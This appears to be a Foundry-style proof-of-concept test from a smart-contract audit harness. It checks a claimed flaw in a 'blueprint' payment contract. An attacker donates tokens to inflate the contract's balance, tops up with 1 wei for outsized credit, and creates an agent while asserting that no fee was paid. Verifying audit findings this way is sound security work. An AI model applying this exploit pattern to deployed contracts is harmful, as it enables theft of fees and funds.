// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9119_L00_r3 is ExhibitHarness {
    address attacker = address(0xBEEF);
    address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        // Attacker has enough to donate AND still pay the 100e18 fee if the claim is false
        mockToken.mint(attacker, 1_000_000e18 + 100e18 + 1);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attacker);
        _victim(feeWallet);
        _setup();

        vm.startPrank(attacker);
        // Donate to inflate contract balance (per claim)
        mockToken.transfer(address(blueprint), 1_000_000e18);
        // Approve enough for the topup + the full fee so we reach the assertion
        mockToken.approve(address(blueprint), 100e18 + 1);
        // Top up with 1 wei to get a huge credit (per claim)
        blueprint.userTopUp(address(mockToken), 1);
        // Create agent using inflated credit
        blueprint.createAgentWithToken(
            projectId, "proposal", address(0), "https://server", address(mockToken)
        );
        vm.stopPrank();

        // Claim: attacker paid nothing (balance unchanged)
        assertEq(mockToken.balanceOf(attacker), 1_000_000e18 + 100e18 + 1, "attacker paid");
    }
}
